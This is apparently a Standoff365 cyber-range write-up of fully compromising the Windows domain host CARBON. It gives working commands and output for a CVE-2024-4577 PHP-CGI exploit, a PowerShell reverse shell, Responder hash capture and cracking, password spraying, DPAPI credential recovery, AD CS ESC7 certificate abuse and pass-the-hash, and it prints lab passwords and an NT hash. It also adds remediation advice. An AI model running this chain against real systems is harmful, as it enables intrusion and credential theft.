+++
date = '2026-12-23T16:26:33+01:00'
draft = false
title = 'Standoff365 Carbon IT Company'
tags = ['standoff365', 'active-directory', 'cve-2024-4577', 'clixml', 'adcs', 'esc7', 'winrm']
image = "featured.jpeg"
summary = """
Walkthrough of compromising CARBON (10.124.249.4) in the Standoff365 standalone segment—chaining XAMPP CVE-2024-4577 RCE, Responder NTLMv2 cracking, SSH password spraying, DPAPI Import-Clixml secret recovery, AD CS ESC7 certificate abuse, and Evil-WinRM pass-the-hash around AV/EDR friction.
"""
+++

# Carbon IT Company

## Executive Summary

**CARBON** (`carbon.standalone.stf` / `carbon.standoff.stf`, `10.124.249.4`) is a Windows Server 2022 (Build 20348) Active Directory and Certificate Services host in the `standoff.stf` domain that demonstrates a realistic multi-stage compromise chain—moving from a misconfigured web stack to credential harvesting, DPAPI-backed secret recovery, AD CS **ESC7** privilege escalation, and AV/EDR-evasive post-exploitation.

Across sessions between July 11 and July 18, 2026, full administrative access was achieved by chaining four primary weaknesses:

* **Unpatched Web Stack (Initial Access):** An exposed XAMPP 8.1.25 instance on TCP 8888 was vulnerable to **CVE-2024-4577**, enabling unauthenticated command execution (`rce.flag`) and a PowerShell reverse shell running as `standoff\httpd`.


* **Coerced Auth & Password Reuse:** Triggering outbound authentication to Responder yielded an NTLMv2 hash for `httpd` that cracked rapidly to `RMysterio1`. Password spraying confirmed reuse on `marat.kiselev` account, opening interactive Windows SSH access on port 22.


* **Exposed PowerShell Secret & ESC7 Abuse:** `C:\Users\marat.kiselev\Documents\creds_for_scripts.xml` contained DPAPI-protected credentials for `emma.shutova@standoff.stf` (`89-news-MOSCOW-wire-13`), recoverable in-context via `Import-Clixml`. Enumeration of the `standoff-CARBON-CA-2` CA revealed overly permissive **ESC7** rights (`ManageCa` and `ManageCertificates`) for Emma Shutova. Manipulating CA/template state, submitting a `SubCA` request for `Administrator` (Request ID 89), force-issuing it, and authenticating with the PFX yielded the Administrator NT hash (`2025795511c87497c788b762fe6321ac`).


* **Defense Friction & WinRM Execution:** Conventional lateral execution paths (`psexec`, `smbexec`, `nxc wmi`, and `wmiexec`) either failed with cleanup/missing-artifact errors, access denials, or hangs consistent with AV/EDR or network inspection interference. Pass-the-hash over **Evil-WinRM** (TCP 5985) succeeded cleanly, allowing retrieval of `lpe.flag` and `ue.flag`.



---

### Attack Chain at a Glance

| Phase | Vector / Artifact | Outcome |
| --- | --- | --- |
| Initial Access | XAMPP 8.1.25 (CVE-2024-4577) on `:8888`| RCE (`rce.flag`) + shell as `standoff\httpd`|
| Credential Access | Responder NTLMv2 capture + Hashcat |Cracked `RMysterio1`; sprayed to `marat.kiselev`|
| Lateral Movement | OpenSSH (`:22`) + `creds_for_scripts.xml` | Recovered `emma.shutova` credentials via `Import-Clixml`|
| Privilege Escalation | AD CS ESC7 on `standoff-CARBON-CA-2` | Issued `Administrator` cert; extracted NT hash|
| Execution & Impact | Evil-WinRM (`:5985`) pass-the-hash | Bypassed SMB/WMI blocks; read `lpe.flag` & `ue.flag`|

### Key Remediation Takeaways

* **Patch & isolate dev stacks:** Retire or firewall XAMPP/PHP runtimes from reachable ports and patch CVE-2024-4577.


* **Eliminate shared passwords & file-stored secrets:** Enforce unique credentials across service/user accounts and avoid storing reusable credentials in user `Documents` folders.


* **Harden AD CS ACLs & monitoring:** Audit `ManageCa`/`ManageCertificates` assignments, restrict `SubCA` publishing/issuance, and alert on CA officer changes and forced approvals.


## Recon

An `nmap` scan of the target revealed the following listening services.

```
PORT      STATE SERVICE       VERSION
22/tcp    open  ssh           OpenSSH for_Windows_8.1 (protocol 2.0)
| ssh-hostkey: 
|   3072 92:ea:2c:d8:58:a4:9a:d0:ce:cc:b6:38:64:fd:7b:81 (RSA)
|   256 8c:ac:63:b9:69:e8:c9:cb:12:3f:f2:b7:7e:a0:55:b4 (ECDSA)
|_  256 90:d3:44:07:68:96:9c:44:92:26:9b:52:d1:fe:fd:89 (ED25519)
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-07-11 04:10:35Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: standoff.stf0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=carbon.standoff.stf
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:carbon.standoff.stf
| Issuer: commonName=standoff-CARBON-CA-2
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-06-16T03:02:54
| Not valid after:  2027-06-16T03:02:54
| MD5:   387f:ff83:8792:56ed:8ded:77c3:b9be:3e93
|_SHA-1: 6da3:8d2a:2c0c:3fc1:c5a6:2d4e:98c1:9584:771f:165b
|_ssl-date: TLS randomness does not represent time
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: standoff.stf0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=carbon.standoff.stf
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:carbon.standoff.stf
| Issuer: commonName=standoff-CARBON-CA-2
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-06-16T03:02:54
| Not valid after:  2027-06-16T03:02:54
| MD5:   387f:ff83:8792:56ed:8ded:77c3:b9be:3e93
|_SHA-1: 6da3:8d2a:2c0c:3fc1:c5a6:2d4e:98c1:9584:771f:165b
|_ssl-date: TLS randomness does not represent time
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: standoff.stf0., Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=carbon.standoff.stf
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:carbon.standoff.stf
| Issuer: commonName=standoff-CARBON-CA-2
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-06-16T03:02:54
| Not valid after:  2027-06-16T03:02:54
| MD5:   387f:ff83:8792:56ed:8ded:77c3:b9be:3e93
|_SHA-1: 6da3:8d2a:2c0c:3fc1:c5a6:2d4e:98c1:9584:771f:165b
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: standoff.stf0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=carbon.standoff.stf
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:carbon.standoff.stf
| Issuer: commonName=standoff-CARBON-CA-2
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-06-16T03:02:54
| Not valid after:  2027-06-16T03:02:54
| MD5:   387f:ff83:8792:56ed:8ded:77c3:b9be:3e93
|_SHA-1: 6da3:8d2a:2c0c:3fc1:c5a6:2d4e:98c1:9584:771f:165b
|_ssl-date: TLS randomness does not represent time
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: STANDOFF
|   NetBIOS_Domain_Name: STANDOFF
|   NetBIOS_Computer_Name: CARBON
|   DNS_Domain_Name: standoff.stf
|   DNS_Computer_Name: carbon.standoff.stf
|   DNS_Tree_Name: standoff.stf
|   Product_Version: 10.0.20348
|_  System_Time: 2026-07-11T04:11:38+00:00
|_ssl-date: 2026-07-11T04:11:47+00:00; -2s from scanner time.
| ssl-cert: Subject: commonName=carbon.standoff.stf
| Issuer: commonName=carbon.standoff.stf
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-06-14T21:52:45
| Not valid after:  2026-12-14T21:52:45
| MD5:   9e9a:3bb8:ecda:42eb:d550:b119:4e52:7c32
|_SHA-1: 9b2a:db90:9d20:6f28:8b44:becb:2db2:5fd8:b497:51f6
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
8888/tcp  open  http          Apache httpd 2.4.58 ((Win64) OpenSSL/3.1.3)
|_http-favicon: Unknown favicon MD5: 6EB4A43CB64C97F76562AF703893C8FD
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
| http-title: Welcome to XAMPP
|_Requested resource was http://carbon.standalone.stf:8888/dashboard/
|_http-server-header: Apache/2.4.58 (Win64) OpenSSL/3.1.3
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49654/tcp open  msrpc         Microsoft Windows RPC
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49670/tcp open  msrpc         Microsoft Windows RPC
49671/tcp open  msrpc         Microsoft Windows RPC
49672/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49675/tcp open  msrpc         Microsoft Windows RPC
51681/tcp open  msrpc         Microsoft Windows RPC
56585/tcp open  msrpc         Microsoft Windows RPC
63951/tcp open  msrpc         Microsoft Windows RPC
63974/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: CARBON; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-07-11T04:11:36
|_  start_date: N/A
|_clock-skew: mean: -2s, deviation: 0s, median: -2s

Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Sat Jul 11 05:11:54 2026 -- 1 IP address (1 host up) scanned in 87.88 seconds
```

## XAMPP and CVE-2024-4577

- Port 8888 hosted a XAMPP web server.
- And nmap in the previous scan, nmap further identified the path `/dashboard` on this server.

![XAMPP Server](./01.png)

- The version of XAMPP was 8.1.25, and a quick vulnerability search showed that it is vulnerable
to **CVE-2024-4577**. This is a critical PHP-CGI argument injection on Windows that lets attackers
leak script source code or execute arbitrary code remotely.
- This vulnerability lets us pass input via the request body to the PHP interpreter and execute
arbitrary code on the target.
- A simple script payload performing an arithmetic sum was first tested to validate the presence
of the vulnerability.

```
curl -XPOST -d '<?php echo 1+1;?>' 'http://carbon.standalone.stf:8888/?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input' -x http://localhost:8080
```
- The expected output of `2` was achieved, suggesting the RCE is present.

![Testing CVE-2024-4577](./02.png)

- In BurpSuite, the request captured from the curl command looked as follows:

![Payload in burp](./03.png)

- Using this vulnerability, the first flag was obtained from the machine `rce.flag`.

```
curl -XPOST -d "<?php system('type C:\\\\rce.flag 2>&1');?>" 'http://carbon.standalone.stf:8888/?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input' -x http://localhost:8080
ff985fdb-ead2-4d94-93f4-643f208d8ab6
```

### Obtain a Reverse Shell

- A powershell reverse shell one-liner was generated with `msfvenom`, and embedded in the request payload.
- The reverse shell connects back to a netcat listener on our attacker machine and grants a command line access to the target.

```
curl -XPOST -d "<?php system('powershell.exe -nop -w hidden -e aQBmACgAWwBJAG4AdABQAHQAcgBdADoAOgBTAGkAegBlACAALQ.....MAKQA7AA==');?>" 'http://carbon.standalone.stf:8888/?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input' -x http://localhost:8080
```

![Reverse shell obtained on target](./04.png)


## Initiating outbound-authentication and collect credentials

- With the attacker machine at `10.127.199.182`, we start the tool `responder` on it,

```
sudo responder -I tun0
```

- Then initiate an outbound SMB connection from the reverse shell we currently have on the target, towards a path on our attacker machine.

```
dir \\10.127.199.182\anything_here
```

- The point is to trigger an authentication as the current user of our reverse shell against our `responder`
server, and capture its NTMLv2 hash.

![NTLMv2 hash captured via responder](./05.png)

- The NTLMv2-SSP hash is then stored in a file and cracked with `hashcat` using the `rockyou.txt` dictionary, located in Parrot OS at `/usr/share/wordlist/rockyou.txt`.

```
hashcat -m 5600 -a3 ./hash.txt ./rockyou.txt
```

![Cracked NTLMv2 hash](./06.png)


## User enumeration

- From the reverse shell, the directory `C:\Users` was listed, and a number of user home directories
were found on the target.

```
 Directory of C:\Users

24.03.2025  18:27    <DIR>          .
31.07.2024  13:44    <DIR>          Administrator
20.06.2026  15:30    <DIR>          emma.shutova
02.08.2024  09:00    <DIR>          exited3n
30.06.2026  21:22    <DIR>          httpd
31.07.2024  16:57    <DIR>          marat.kiselev
24.03.2025  18:27    <DIR>          ptdadmin
```

- Furthermore, with the `net user` command, we get a better idea of all account names configured on the machine (including AD accounts).

```
<SNIP>
Administrator            ajgul.zharkova           ajrat.nikolaev
ajrat.tereshko           ajrat.ushakov            albert.dolgikh                 
albert.losev             aleksand.panteleev       alesya.yashina                 
alevtina.erofeeva        alevtina.kozina          alfiya.zyryanova               
angelina.tarakanova      anton.kirilenko          anton.ovchinnikov        
arkadij.belskij          arkadij.galkin           artem.kondratev 
<SNIP>
```

- A usernames list file was built out of all these usernames called `users.txt`, and the earlier cracked password was sprayed against all these usernames to find instances of password reuse.

```
nxc smb carbon.standalone.stf -u users.txt -p 'RMysterio1' --continue-on-success | grep -v 'STATUS_LOGON_FAILURE'
```

- In addition to the originally compromised `standoff\httpd` account, the password also worked for the account `marat.kiselev`.

![password reuse on marat.kiselev](./07.png)

![password reuse on marat.kiselev](./08.png)

- The same password also worked for the account `marat.kiselev` over SSH, granting a fully interactive shell as the user.

![password reuse on marat.kiselev over SSH](./09.png)


## SSH Access

- With SSH access to the target as `marat.kiselev`, the first done was to list the privileges of this user.

```
ssh marat.kiselev@carbon.standalone.stf
whoami /priv
```

![SSH access as marat.kiselev](./10.png)

- During enumeration, the file `C:\Users\marat.kiselev\Documents\creds_for_scripts.xml` was found in this user's
home directory.

```
standoff\marat.kiselev@CARBON C:\Users\marat.kiselev>dir Documents
 Volume in drive C has no label.
 Volume Serial Number is 8E83-DC1B

 Directory of C:\Users\marat.kiselev\Documents

31.07.2024  21:59    <DIR>          .
31.07.2024  16:57    <DIR>          ..
31.07.2024  17:40             1 568 creds_for_scripts.xml
```

```xml
<Objs Version="1.1.0.1" xmlns="http://schemas.microsoft.com/powershell/2004/04">
  <Obj RefId="0">
    <TN RefId="0">
      <T>System.Management.Automation.PSCredential</T>
      <T>System.Object</T>
    </TN>
    <ToString>System.Management.Automation.PSCredential</ToString>
    <Props>
      <S N="UserName">emma.shutova@standoff.stf</S>
      <SS N="Password">01000000d08c9ddf0115d1118c7a00c04fc297eb01000000fd44c554a2d9fb4e8bcea694b5d37c8c0000000002000000000003660000c000000010000000acba5344f69597c849ec2ebd18d798850000000004800000a0000000100000009012e98870c4258b95cbfd7eb33e57893000000078f99006e86c8cb47cc2ff896457e6ddbdc5301705754a4edcb59c11c1e97609ee0f1214268579bf3d26f9bc157d53a5140000004163fe59cacc857e14bdd755d46a715f272d3485</SS>
    </Props>
  </Obj>
</Objs>
```

- This file seems to have been created by the `Export-Clixml` command, used when we need to export the credentials
of an account into a file which a powershell script can import using the `Import-Clixml` command.
- The clixml format is an xml format used by Microsoft for storing deeply nested powershell objects into XML.
- By using the `Import-Clixml` command, we can recover back the cleartext credentials of the account encrypted in this file.

```powershell
$Credential = Import-Clixml -Path ".\Documents\creds_for_scripts.xml"
```

```powershell
[PSCustomObject]@{
	Username = $Credential.GetNetworkCredential().username
	Password = $Credential.GetNetworkCredential().password
}
```

![Recover credentials from clixml file](./11.png)

- Through this process, the credential for the account `emma.shutova` was obtained.

```
emma.shutova@standoff.stf:89-news-MOSCOW-wire-13
```

## Recon in AD domain

- During reconnaissance on the AD domain , `netexec` detected the presence of a PKI Infrastructure.
- This suggests that the server also acts as Certificate Authority. This is thanks to the presence of the Active Directory Certificate Service (ADCS).

```
nxc ldap 10.124.249.4 -u marat.kiselev -p 'RMysterio1' -M adcs
```

![Detection of PKI enrollment server on target](./12.png)

- This prompted us to search for misconfigurations in the AD CS service using `certipy-ad`.

```
pip install certipy-ad
```

- Using the `emma.shutova` account, we searched for AD CS misconfigurations on the target.

```
certipy find -u emma.shutova -p '89-news-MOSCOW-wire-13' -target 10.124.249.4 -text -vulnerable
```

![Certipy detected ESC7 misconfiguration](./13.png)

- Certipy reported the presence of ESC7 vulnerability, which is a situation of overly permissive access
controls on a Certificate Authority (`ManageCA` and `ManageCertificates`) potentially leading to
privilege escalation or full domain compromise.


## Exploiting ESC7 AD CS.

- This vulnerability depends on 2 AD CS permissions:
    - `Manage Certificates`: This permission allows a principal to remotely approve, deny, or issue a certificate request, specifically from default certificate templates like `SubCA`, which require manager approval. An attacker with this right can approve their own fraudulent requests.
    - `Manage CA`: Grants administrative control over CA settings. It enables an attacker to toggle dangerous flags within a certificate, enabling them to request certificates on behalf of highly privileged domain accounts.
    - An attacker usually starting out with `Manage CA` role only, will modify the CA settings to grant their own account `ManageCertificates` role.
- The exploitation procedure is as follows:
    - Attacker identifies an AD user or computer object with `Manage CA` or `ManageCertificates` permissions on the CA (with a tool like `certipy-ad`).
    - Attacker requests a certificate from the `SubCA` template.
    - Using the `ManageCertificates` permission, attacker auto approves their request, allowing them to download a valid certificate for a highly privileged account.
    - Attacker authenticates using the valid certificate and extracts the NT hash of the account associated to the certificate.
    - This happens without any changes to the AD domain and without standard signs of compromising credentials.
- `emma.shutova` was appointed as an officer CA (Certificate Manager). This gives her the `ManageCertificates` role in case she only has the `ManageCA` role.

```
certipy ca -ca 'standoff-CARBON-CA-2' -u emma.shutova -p '89-news-MOSCOW-wire-13' -add-officer emma.shutova -dc-ip 10.124.249.4
```

![Giving ManageCertificates role to emma.shutova](./14.png)

- Enabled CA templates on the target were listed.

```
certipy ca -ca 'standoff-CARBON-CA-2' -u emma.shutova -p '89-news-MOSCOW-wire-13' -list-templates -dc-ip 10.124.249.4
```

![List enabled CA templates](./15.png)

- A certificate template in AD CS is a blueprint for creating digital certificates. It contains rules, permissions and security settings for issuing certificates which clients can reuse to build certificates instead of building them from scratch each time.
- The `SubCA` template is a frequent target for Domain privilege escalation techniques, it is a default built-in certificate template in AD CS. It is intended for administrators to issue certificates to subordinate (intermediate) CAs, to build multi-tier PKI hierarchy.
- It is a target because it has **Universal Authentication**, since it acts as an intermediate CA, an attacker who obtains a certificate signed by the `SubCA` template can use it to forge client authentication certificates for any user in the domain (including Domain Administrators).
- Enabling a certificate template on a CA means publishing it from the database so that users can begin issuing certificates out of it. To do this with `certipy`, the user must have `Manage CA` permission over the CA (`ESC7`)

```
certipy ca -ca 'standoff-CARBON-CA-2' -u emma.shutova -p '89-news-MOSCOW-wire-13' -enable-template SubCA -dc-ip 10.124.249.4
```

![Enabled SubCA template](./16.png)

- The next step was to request a certifcate on behalf of the Administrator user.

```
certipy req -ca 'standoff-CARBON-CA-2' -u emma.shutova -p '89-news-MOSCOW-wire-13' -template SubCA -dc-ip 10.124.249.4 -upn Administrator
```

```
[*] Requesting certificate via RPC
[*] Request ID is 89
[-] Got error while requesting certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
Would you like to save the private key? (y/N): y
[*] Saving private key to '89.key'
[*] Wrote private key to '89.key'
[-] Failed to request certificate
```

- The error `CERTSRV_E_TEMPLATE_DENIED` was obtained, indicating we don't have standard Enroll permissions on the `SubCA` template, because only groups like Domain Admins usually have enrollment rights for `SubCA`. The CA automatically rejects the direct request.
- However, the **Request ID: 89** was successfully generated, and the private key `89.key` saved. The next step was to use the `ManageCertificates` permission to force the approval of the denied request.
- The request was approved using the following command, and a certificate was issued.

```
certipy ca -ca 'standoff-CARBON-CA-2' -u emma.shutova -p '89-news-MOSCOW-wire-13' -issue-request 89 -dc-ip 10.124.249.4
```

![Approving certificate request](./17.png)

- The issued certificate was retrieved through its ID.

```
certipy req -ca 'standoff-CARBON-CA-2' -u emma.shutova -p '89-news-MOSCOW-wire-13' -dc-ip 10.124.249.4 -retrieve 89
```

![retrieving issued certificate following approval](./18.png)

- The Administrator hash was subsequently extracted from the certificate. The command below performs certificate-based authentication to obtain Kerberos tickets, NT hashes or establish LDAP connection.

```
certipy auth -pfx administrator.pfx -domain standoff.stf -dc-ip 10.124.249.4
```

![Extract administrator hash from certificate](./19.png)

```
aad3b435b51404eeaad3b435b51404ee:2025795511c87497c788b762fe6321ac
```

## Obtain remote access

- The final step in the exploitation is actually using the Administrator's NT hash, and landing a
shell on  the target.
- To achieve this, a number of methods were attempted.

### `impacket-psexec`

- The command below is supposed to help execute `cmd.exe` on the target.

```
impacket-psexec -hashes "aad3b435b51404eeaad3b435b51404ee:2025795511c87497c788b762fe6321ac" "standoff.stf/Administrator@10.124.249.4" cmd.exe
```

![impacket-psexec for remote access](./20.png)

- `psexec` returns an error about performing uninstallation, which from google search is due to AV/EDR on the target detecting the `psexec` binary before the service could run or establish a connection pipe.
- Impacket script panicked and attempted to run its built-in cleanup sequence to erase the service configuration and output the error about performing the uninstallation.


### `netexec smb`

- Trying `nxc smb` outputs that the hash is correct, but it is unable to retrieve the output file for the command executed, which also suggests AV presence.
- When `netexec` executes its commands via SMB, it stores the output in a file on the target, then reads that file from SMB to display its content on our terminal.

```
nxc smb 10.124.249.4 -d standoff.stf -u Administrator -H "aad3b435b51404eeaad3b435b51404ee:2025795511c87497c788b762fe6321ac" -x 'whoami'
```

```
SMB         10.124.249.4    445    CARBON           [*] Windows Server 2022 Build 20348 x64 (name:CARBON) (domain:standoff.stf) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.124.249.4    445    CARBON           [+] standoff.stf\Administrator:2025795511c87497c788b762fe6321ac (Pwn3d!)
SMB         10.124.249.4    445    CARBON           [-] wmiexec: Could not retrieve output file, it may have been detected by AV. If it is still failing, try the 'wmi' protocol or another exec method
SMB         10.124.249.4    445    CARBON           [+] Executed command via wmiexec
```

![netexec smb for remote access](./21.png)


### `impacket-smbexec`

- `impacket-smbexec` is another way to obtain command execution on a Windows server using an NT Hash.
- It creates a temporary Windows service (formally named `BTOBTO`), which runs a command string with `cmd.exe`.
- It routes the output of the command to a temporary file hosted on an administrative share like `C$\_output` and reads the file to display it, then deletes it.

```
impacket-smbexec -hashes "aad3b435b51404eeaad3b435b51404ee:2025795511c87497c788b762fe6321ac" 'standoff.stf/Administrator@10.124.249.4'
```

![Impacket-smbexec errors out](./22.png)

- We obtain the error above `STATUS_OBJECT_NAME_NOT_FOUND`, which suggests that an AV might have terminated the service or deleted the hidden output file before `smbexec` could read it. Since the file disappeared, impacket throws an error about the object name not found.


### `impacket-wmiexec`

- This module of impacket uses the Windows Management Instrumention (WMI), which is a Microsoft's built-in framework for querying system info, automating tasks, and managing Windows devices locally or remotely. 
- Unlike `psexec` and `smbexec`, which create files or services on the target system, `wmiexec` uses WMI to spawn a semi-interactive shell under the `WmiPrvSE.exe` process provider. It doesn't create services or temporary executables, thus making it harder for AV to flag.
- However, executing `impacket-wmiexec` got stuck.

```
impacket-wmiexec -hashes "aad3b435b51404eeaad3b435b51404ee:2025795511c87497c788b762fe6321ac" standoff.stf/Administrator@10.124.249.4
```

![impacket-wmiexec stuck](./23.png)


### `nxc wmi`

- The next command which was also tested was `netexec wmi` sub command, which also uses WMI to achieve remote
command execution.
- Executing it resulted into the error `RPC_S_ACCESS_DENIED`

```
nxc wmi 10.124.249.4 -d standoff.stf -u Administrator -H "aad3b435b51404eeaad3b435b51404ee:2025795511c87497c788b762fe6321ac" -x 'whoami'
```

![nxc wmi](./24.png)


### `Evil-WinRM`

- `Evil-WinRM` is an opensource ruby-based shell to establish interactive PowerShell sessions on remote Windows systems over the Windows Remote Management (WinRM) protocol.
- WinRM typically operates on ports 5985 (http) or 5986 (https), and behaves almost like standard web traffic, so firewalls almost always leave it.
- Port 5985 was found to be opened during reconnaissance, so authenticating against it using the Administrator's hash was also tested.

```
evil-winrm -i 10.124.249.4 -u Administrator -H 2025795511c87497c788b762fe6321ac
```

![evil-winrm Admin shell](./25.png)

- An Administrator shell was obtained on the target, and the last 2 flags were obtained.


```
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type lpe.flag
9f4f43a4-54d5-4132-acc9-eb64c58fe537
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type ue.flag
bf24b87c-b80e-4951-828e-ad72880aae6e
*Evil-WinRM* PS C:\Users\Administrator\Desktop> 
```

## Ref

- [kiberjen writeup](https://habr.com/ru/companies/pt/articles/1042936/)
- https://github.com/AlperenY-cs/CVE-2024-4577
- https://0xdf.gitlab.io/2018/10/11/pwk-notes-post-exploitation-windows-file-transfers.html
- https://powershellisfun.com/2024/08/09/using-export-clixml-and-import-clixml-for-credentials-in-powershell-scripts/
- https://www.thehacker.recipes/ad/movement/adcs/
- https://www.thehacker.recipes/ad/movement/adcs/certificate-templates
- https://docs.specterops.io/ghostpack-docs/Certify.wik-mdx/esc7-vulnerable-certificate-authority-access-control#ca-security-roles